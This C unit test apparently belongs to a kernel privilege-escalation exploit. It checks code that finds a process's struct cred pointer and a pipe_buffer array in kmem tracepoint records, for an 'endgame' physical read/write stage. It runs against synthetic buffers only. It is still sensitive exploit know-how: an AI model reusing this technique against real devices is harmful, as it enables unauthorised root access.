/* Host test for the runtime cred-signature discovery in timer98260.c.
 * Reproduces the 16.2.17.0 test-device observation: table cred_req=0xb0
 * (BTF sizeof), runtime cred pair 0xb8/0xc0 x2 among a busy histogram.
 * Also covers the event-id filtering: kmem:kmalloc records (byte-identical
 * layout, left armed by a same-boot ksu handoff) must not poison the
 * kmem_cache_alloc discovery or fake the pipe_buffer array in the
 * endgame's physrw_scan_exact. */
#define main t98260_disabled_main
#include "timer98260.c"
#undef main

#include <assert.h>

static unsigned char buf[256 * 1024];

/* One kmem_cache_alloc record in the layout scan_cred_allocs uses:
 *   [i-12] pid(u32)  [i-8] site(u64)  [i] ptr(u64)  [i+8] req(u64)  [i+16] alloc(u64)
 * `at` is where the pid goes; keep records >= 64 bytes apart and past i=16. */
static size_t put_rec(size_t at, unsigned pid, unsigned long long req,
                      unsigned long long alloc, unsigned long long ptr)
{
    unsigned long long site = 0xffffffc008100000ULL;
    memcpy(buf + at, &pid, 4);
    memcpy(buf + at + 4, &site, 8);
    memcpy(buf + at + 12, &ptr, 8);
    memcpy(buf + at + 20, &req, 8);
    memcpy(buf + at + 28, &alloc, 8);
    return at + 64;
}

/* Same record, plus the tracefs event id word that sits 4 bytes before
 * the pid (low 16 bits are the id the scanners filter on when the id
 * files were readable). */
static size_t put_rec_id(size_t at, unsigned pid, unsigned id,
                         unsigned long long req, unsigned long long alloc,
                         unsigned long long ptr)
{
    at = put_rec(at, pid, req, alloc, ptr);
    memcpy(buf + at - 64 - 4, &id, 4);
    return at;
}

int main(void)
{
    size_t n = 64;
    unsigned pid = 21576;
    unsigned long long cred_ptr = 0xffffff8954185400ULL, site = 0, R = 0;
    unsigned long long dreq = 0, dalloc = 0;
    int c;

    /* The exact histogram from the device log. */
    for (int i = 0; i < 40; i++) n = put_rec(n, pid, 0xc8, 0xc8, 0xffffff89aaaa0000ULL + i);
    for (int i = 0; i < 45; i++) n = put_rec(n, pid, 0x100, 0x100, 0xffffff89bbbb0000ULL + i);
    for (int i = 0; i < 9; i++) n = put_rec(n, pid, 0x78, 0x80, 0xffffff89cccc0000ULL + i);
    for (int i = 0; i < 2; i++) n = put_rec(n, pid, 0xb8, 0xc0, cred_ptr + i * 0xc0);
    for (int i = 0; i < 8; i++) n = put_rec(n, pid, 0x108, 0x140, 0xffffff89dddd0000ULL + i);
    for (int i = 0; i < 3; i++) n = put_rec(n, pid, 0xd0, 0xd0, 0xffffff89eeee0000ULL + i);

    /* 1. table signature (0xb0, like the BTF-derived value) matches nothing */
    g_geo.cred_req = 0xb0;
    g_geo.cred_alloc = 0;
    c = scan_cred_allocs(buf, n, (int)pid, &site, &R);
    assert(c == 0 && R == 0);

    /* 2. discovery picks the unique count==2 cred-sized pair */
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 1);
    assert(dreq == 0xb8 && dalloc == 0xc0);

    /* 3. adopting it makes the scan find both records, first ptr = cred */
    g_geo.cred_req = dreq;
    g_geo.cred_alloc = dalloc;
    R = 0;
    c = scan_cred_allocs(buf, n, (int)pid, &site, &R);
    assert(c == 2);
    assert(R == cred_ptr);
    assert((site & 0x1fffff) == (0xffffffc008100000ULL & 0x1fffff));

    /* 4. ambiguity: a second count==2 cred-sized pair blocks adoption */
    n = put_rec(n, pid, 0x90, 0x98, 0xffffff89ffff0000ULL);
    n = put_rec(n, pid, 0x90, 0x98, 0xffffff89ffff00c0ULL);
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 0);

    /* 5. no count==2 pair at all (exec missed) blocks adoption too */
    memset(buf, 0, sizeof(buf));
    n = 64;
    for (int i = 0; i < 7; i++) n = put_rec(n, pid, 0xc8, 0xc8, 0xffffff89aaaa0000ULL + i);
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 0);

    /* 6. other-pid records never pollute the child's histogram */
    memset(buf, 0, sizeof(buf));
    n = 64;
    n = put_rec(n, pid + 1, 0xb8, 0xc0, 0xffffff89aaaa0000ULL);
    n = put_rec(n, pid + 1, 0xb8, 0xc0, 0xffffff89aaaa00c0ULL);
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 0);

    /* 7. pre-armed kmem:kmalloc records (same byte layout, another event)
     * must not poison the kmem_cache_alloc discovery once the id files
     * were readable.  The kmalloc-id records below would both fake the
     * cred pair's count (2 -> 4, no unique count==2 left) and add a second
     * count==2 candidate -- unfiltered, adoption must fail. */
    memset(buf, 0, sizeof(buf));
    n = 64;
    g_t_kmem_alloc = 0x211;
    g_t_kmalloc = 0x4d2;
    g_t_kmalloc_node = 0x4d3;
    /* a kmalloc-id record with the cred sizes sits FIRST in the buffer */
    n = put_rec_id(n, pid, 0x4d2, 0xb8, 0xc0, 0xffffff89dead0000ULL);
    for (int i = 0; i < 40; i++) n = put_rec_id(n, pid, 0x211, 0xc8, 0xc8, 0xffffff89aaaa0000ULL + i);
    for (int i = 0; i < 2; i++) n = put_rec_id(n, pid, 0x211, 0xb8, 0xc0, cred_ptr + i * 0xc0);
    for (int i = 0; i < 2; i++) n = put_rec_id(n, pid, 0x4d2, 0x90, 0x98, 0xffffff89bbbb0000ULL + i);
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 1);
    assert(dreq == 0xb8 && dalloc == 0xc0);
    g_geo.cred_req = dreq;
    g_geo.cred_alloc = dalloc;
    R = 0;
    c = scan_cred_allocs(buf, n, (int)pid, &site, &R);
    assert(c == 2 && R == cred_ptr);

    /* 8. ...but with the id files unreadable (ids 0) the same buffer keeps
     * the historical unfiltered behaviour -- and that is the poisoning
     * mode: the kmalloc record inflates the real pair's count (2 -> 3)
     * while the kmalloc-only 0x90/0x98 pair becomes the unique count==2
     * candidate, so the discovery silently adopts a noise pair. */
    g_t_kmem_alloc = g_t_kmalloc = g_t_kmalloc_node = 0;
    assert(discover_cred_signature(buf, n, (int)pid, &dreq, &dalloc) == 1);
    assert(dreq == 0x90 && dalloc == 0x98);

    /* 9. physrw_scan_exact counts only kmem:kmalloc / kmem:kmalloc_node
     * records of the wanted size -- a kmem_cache_alloc record of the same
     * size (the always-on event stays armed in the endgame window too)
     * must not fake the pipe_buffer array. */
    memset(buf, 0, sizeof(buf));
    n = 64;
    g_t_kmem_alloc = 0x211;
    g_t_kmalloc = 0x4d2;
    g_t_kmalloc_node = 0x4d3;
    {
        unsigned long long array_ptr = 0xffffff8912345300ULL, out = 0;

        n = put_rec_id(n, pid, 0x211, 0x280, 0x280, 0xffffff89cafe0000ULL);
        n = put_rec_id(n, pid, 0x211, 0x280, 0x280, 0xffffff89cafe0100ULL);
        n = put_rec_id(n, pid, 0x4d3, 0x280, 0x280, array_ptr - 0x40);
        n = put_rec_id(n, pid, 0x4d2, 0x280, 0x280, array_ptr);
        c = physrw_scan_exact(buf, n, (int)pid, 0x280, &out);
        assert(c == 2 && out == array_ptr - 0x40);
    }

    printf("cred discovery: all checks passed\n");
    return 0;
}
